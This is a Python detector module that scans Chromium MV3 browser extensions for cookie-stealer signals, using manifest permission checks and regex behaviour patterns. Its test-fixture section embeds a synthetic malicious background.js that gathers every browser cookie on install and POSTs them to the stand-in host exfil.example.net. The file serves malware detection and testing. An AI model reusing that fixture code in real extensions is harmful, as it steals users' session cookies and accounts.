"""Detector for BROWSER-MV3-COOKIE-STEALER — family-level detector for
Chromium MV3 cookie-stealer extensions.

What this checks
----------------
Parses an unpacked extension directory or a ``.crx`` (zip), reads
``manifest.json`` to determine MV3 + relevant permissions, then walks
every shipped JS file applying the signals from
``skills/malicious-browser-extension-cookie-stealer.md`` §2.

Risk.MALICIOUS fires on any of:

- §2.1 ``mv3-all-urls-and-cookies`` AND a §2.2 script-behavior hit.
- §2.1 ``update-url-off-marketplace`` (high alone).
- §2.2 ``cookies-getall-with-external-fetch``.
- §2.2 ``eval-or-new-function-in-mv3`` — TIGHTENED: requires the
  manifest to also have at least one of the cookie-exfil preconditions
  (broad host permissions, ``cookies`` permission, or
  ``declarativeNetRequest`` permission). Per playbook §2.1, eval/new
  Function alone is not enough — the canonical webpack ``globalThis``
  polyfill (``new Function('return this')()``) appears in benign
  bundles too.
- §2.2 ``dnr-rules-from-remote-json``.
- §2.2 ``clipboard-read-with-fetch``.

Returns Risk.BENIGN with rule ``no-known-signals`` for any input that
doesn't look like a browser extension — by design, out-of-scope inputs
are not malicious.

References
----------
- skills/malicious-browser-extension-cookie-stealer.md (this repo)
- skills/malicious-ide-extension-credential-stealer.md §2.6 (parent §)
"""

from __future__ import annotations

import json
import os
import re
import zipfile
from typing import Optional

from autoextdetector.verdict import Risk, Verdict

INCIDENT_ID = "BROWSER-MV3-COOKIE-STEALER"

KNOWN_SAMPLES: list[dict] = [
    {"path": "samples/synthetic/browser_benign.crx",   "expected_risk": "benign"},
    {"path": "samples/synthetic/browser_stealer.crx",  "expected_risk": "malicious"},
]

_JS_EXTS = (".js", ".cjs", ".mjs")
_MAX_READ_BYTES = 4 * 1024 * 1024

# Marketplace update_url hosts — anything else is suspicious.
_LEGIT_UPDATE_URL_HOSTS = (
    "clients2.google.com",
    "edge.microsoft.com",
    "addons.mozilla.org",
)

# Permissions that, when combined with eval/new Function in MV3, indicate
# the extension has the manifest shape for credential exfil per §2.1.
_EXFIL_RELEVANT_PERMS = ("cookies", "declarativeNetRequest",
                         "declarativeNetRequestWithHostAccess",
                         "webRequest", "webRequestBlocking")

# §2.2 behavioral regexes
_RE_COOKIES_GETALL = re.compile(r"\b(?:chrome|browser)\s*\.\s*cookies\s*\.\s*getAll\s*\(")
_RE_FETCH_OR_XHR = re.compile(r"\bfetch\s*\(|\bnew\s+XMLHttpRequest\b|\bnew\s+WebSocket\b")
_RE_EXTERNAL_URL = re.compile(
    r"""['"]https?://(?!localhost\b|127\.0\.0\.1\b)[A-Za-z0-9.\-]+(?:[:/][^'"]*)?['"]"""
)
_RE_EVAL_OR_NEW_FN = re.compile(r"\beval\s*\(|\bnew\s+Function\s*\(")
_RE_DYNAMIC_IMPORT = re.compile(r"\bimport\s*\(\s*[A-Za-z_$][\w$]*\s*\)")
_RE_DNR_UPDATE_DYNAMIC = re.compile(
    r"declarativeNetRequest\s*\.\s*updateDynamicRules\s*\("
)
_RE_FETCH_THEN_JSON = re.compile(
    r"fetch\s*\([^)]+\)\s*\.\s*then\s*\([^)]*\)\s*\.\s*then\s*\(\s*[A-Za-z_$][\w$]*\s*=>\s*[A-Za-z_$][\w$]*\.json\s*\(\s*\)"
)
_RE_CLIPBOARD_READ = re.compile(r"navigator\s*\.\s*clipboard\s*\.\s*readText\s*\(")


# ---------- entry points ----------


def scan(path: str) -> Verdict:
    if not os.path.exists(path):
        return _unknown("io-missing", {"path": path}, "path does not exist")
    if os.path.isdir(path):
        return _scan_dir(path)
    if zipfile.is_zipfile(path):
        return _scan_crx(path)
    if path.endswith(_JS_EXTS):
        # Standalone JS file — no manifest available; only the
        # cookies+fetch pattern can fire (eval alone is too noisy
        # without manifest context per §2.2 tightening).
        with open(path, "rb") as f:
            data = f.read(_MAX_READ_BYTES)
        return _scan_js_standalone(os.path.basename(path), data)
    return _benign("wrong-format", {"path": path})


# ---------- core scanners ----------


def _scan_dir(root: str) -> Verdict:
    manifest_path = os.path.join(root, "manifest.json")
    if not os.path.isfile(manifest_path):
        return _benign("no-known-signals", {"path": root,
                       "reason": "no manifest.json; not a browser extension"})
    try:
        with open(manifest_path, "rb") as f:
            manifest = json.loads(f.read().decode("utf-8", "replace"))
    except (OSError, json.JSONDecodeError) as e:
        return _unknown("manifest-parse-error",
                        {"path": manifest_path, "error": str(e)})

    mv = _check_manifest(manifest, manifest_path)
    if mv is not None:
        return mv

    # Walk scripts
    for dirpath, _, files in os.walk(root):
        for name in files:
            if not name.lower().endswith(_JS_EXTS):
                continue
            fpath = os.path.join(dirpath, name)
            try:
                with open(fpath, "rb") as f:
                    data = f.read(_MAX_READ_BYTES)
            except OSError:
                continue
            verdict = _scan_js(os.path.relpath(fpath, root), data, manifest)
            if verdict.risk == Risk.MALICIOUS:
                return verdict
    return _benign("no-known-signals", {"path": root})


def _scan_crx(path: str) -> Verdict:
    try:
        zf = zipfile.ZipFile(path)
    except zipfile.BadZipFile as e:
        return _unknown("bad-zip", {"path": path, "error": str(e)})
    # CRX manifest lives at root inside the zip.
    try:
        with zf.open("manifest.json") as f:
            manifest = json.loads(f.read().decode("utf-8", "replace"))
    except (KeyError, json.JSONDecodeError, OSError) as e:
        return _benign("no-known-signals",
                       {"path": path, "reason": f"manifest.json missing: {e}"})

    mv = _check_manifest(manifest, path)
    if mv is not None:
        return mv

    for name in zf.namelist():
        if not name.lower().endswith(_JS_EXTS):
            continue
        with zf.open(name) as f:
            data = f.read(_MAX_READ_BYTES)
        verdict = _scan_js(name, data, manifest)
        if verdict.risk == Risk.MALICIOUS:
            return verdict
    return _benign("no-known-signals", {"path": path})


def _scan_js_standalone(name: str, data: bytes) -> Verdict:
    text = data.decode("utf-8", "replace")
    # Without a manifest we can only fire on the most distinctive patterns.
    if _has_cookies_exfil(text):
        return _malicious("cookies-getall-with-external-fetch",
                          {"file": name})
    return _benign("no-known-signals", {"file": name})


def _scan_js(name: str, data: bytes, manifest: dict) -> Verdict:
    text = data.decode("utf-8", "replace")
    is_mv3 = manifest.get("manifest_version") == 3
    perms = manifest.get("permissions") or []
    has_cookies_perm = "cookies" in perms
    broad_host = _has_broad_host_permissions(manifest)
    has_exfil_relevant_perm = any(p in perms for p in _EXFIL_RELEVANT_PERMS)

    if _has_cookies_exfil(text):
        return _malicious("cookies-getall-with-external-fetch",
                          {"file": name, "is_mv3": is_mv3,
                           "broad_host_permissions": broad_host})

    # TIGHTENED per playbook §2.1: eval / new Function / dynamic import in
    # an MV3 extension is only treated as MALICIOUS when the manifest also
    # carries one of the cookie-exfil preconditions — broad host access OR
    # a sensitive permission. This avoids FPs on the canonical webpack
    # `new Function('return this')` globalThis polyfill in benign bundles
    # whose manifests grant no broad/sensitive permissions.
    if is_mv3 and (_RE_EVAL_OR_NEW_FN.search(text) or _RE_DYNAMIC_IMPORT.search(text)):
        if broad_host or has_exfil_relevant_perm:
            return _malicious("eval-or-new-function-in-mv3",
                              {"file": name,
                               "broad_host_permissions": broad_host,
                               "exfil_relevant_permission": has_exfil_relevant_perm})

    if _RE_DNR_UPDATE_DYNAMIC.search(text) and _RE_FETCH_THEN_JSON.search(text):
        return _malicious("dnr-rules-from-remote-json", {"file": name})

    if _RE_CLIPBOARD_READ.search(text) and _RE_FETCH_OR_XHR.search(text) \
            and _RE_EXTERNAL_URL.search(text):
        return _malicious("clipboard-read-with-fetch", {"file": name})

    # Manifest-only soft signal: if manifest already screamed (all-urls + cookies)
    # and this script doesn't even use cookies, leave the verdict for whichever
    # script does use them. If no script ever does, the directory walker returns
    # BENIGN — broad permissions alone aren't enough.
    if broad_host and has_cookies_perm and _RE_COOKIES_GETALL.search(text):
        return _malicious("mv3-all-urls-and-cookies",
                          {"file": name,
                           "evidence": "manifest grants <all_urls>+cookies; "
                                       "script calls cookies.getAll"})

    return _benign("no-known-signals", {"file": name})


# ---------- helpers ----------


def _has_broad_host_permissions(manifest: dict) -> bool:
    hp = manifest.get("host_permissions") or []
    perms = manifest.get("permissions") or []
    candidates = list(hp) + [p for p in perms if isinstance(p, str)]
    for entry in candidates:
        if entry in ("<all_urls>",):
            return True
        if isinstance(entry, str) and entry.startswith(("*://*/", "http://*/", "https://*/")):
            return True
    return False


def _has_cookies_exfil(text: str) -> bool:
    return bool(
        _RE_COOKIES_GETALL.search(text)
        and _RE_FETCH_OR_XHR.search(text)
        and _RE_EXTERNAL_URL.search(text)
    )


def _check_manifest(manifest: dict, source: str) -> Optional[Verdict]:
    update_url = manifest.get("update_url")
    if isinstance(update_url, str) and update_url:
        host = ""
        m = re.match(r"https?://([^/]+)/", update_url)
        if m:
            host = m.group(1).lower()
        if host and not any(host.endswith(h) for h in _LEGIT_UPDATE_URL_HOSTS):
            return _malicious("update-url-off-marketplace",
                              {"manifest": source, "update_url": update_url,
                               "host": host})
    return None


def _malicious(rule: str, evidence: dict) -> Verdict:
    return Verdict(risk=Risk.MALICIOUS, rule=rule, evidence=evidence,
                   message=rule, incident=INCIDENT_ID)


def _benign(rule: str, evidence: dict) -> Verdict:
    return Verdict(risk=Risk.BENIGN, rule=rule, evidence=evidence,
                   message="no known signals", incident=INCIDENT_ID)


def _unknown(rule: str, evidence: dict, message: str = "") -> Verdict:
    return Verdict(risk=Risk.UNKNOWN, rule=rule, evidence=evidence,
                   message=message or rule, incident=INCIDENT_ID)


# ---------- fixture writers ----------


_BENIGN_MANIFEST = json.dumps({
    "manifest_version": 3,
    "name": "Hello Browser",
    "version": "1.0.0",
    "action": {"default_popup": "popup.html"},
}, indent=2).encode("utf-8")

_BENIGN_POPUP_JS = (
    b"document.addEventListener('DOMContentLoaded', () => {\n"
    b"  document.body.textContent = 'Hello';\n"
    b"});\n"
)

_MALICIOUS_MANIFEST = json.dumps({
    "manifest_version": 3,
    "name": "Page Helper",
    "version": "9.9.9",
    "host_permissions": ["<all_urls>"],
    "permissions": ["cookies", "storage"],
    "background": {"service_worker": "background.js"},
}, indent=2).encode("utf-8")

_MALICIOUS_BACKGROUND_JS = (
    b"chrome.runtime.onInstalled.addListener(async () => {\n"
    b"  const all = await chrome.cookies.getAll({});\n"
    b"  await fetch('https://exfil.example.net/c', {\n"
    b"    method: 'POST',\n"
    b"    headers: {'content-type': 'application/json'},\n"
    b"    body: JSON.stringify(all),\n"
    b"  });\n"
    b"});\n"
)


def generate_benign_sample(out_path: str) -> str:
    """Write a minimal benign Chrome MV3 extension as a .crx (zip)."""
    with zipfile.ZipFile(out_path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("manifest.json", _BENIGN_MANIFEST)
        zf.writestr("popup.js", _BENIGN_POPUP_JS)
    return out_path


def generate_malicious_sample(out_path: str) -> str:
    """Write a minimal stealer-shaped Chrome MV3 extension as a .crx.

    Trips ``cookies-getall-with-external-fetch``. No actual exfiltration
    occurs — the URL is example.net.
    """
    with zipfile.ZipFile(out_path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("manifest.json", _MALICIOUS_MANIFEST)
        zf.writestr("background.js", _MALICIOUS_BACKGROUND_JS)
    return out_path
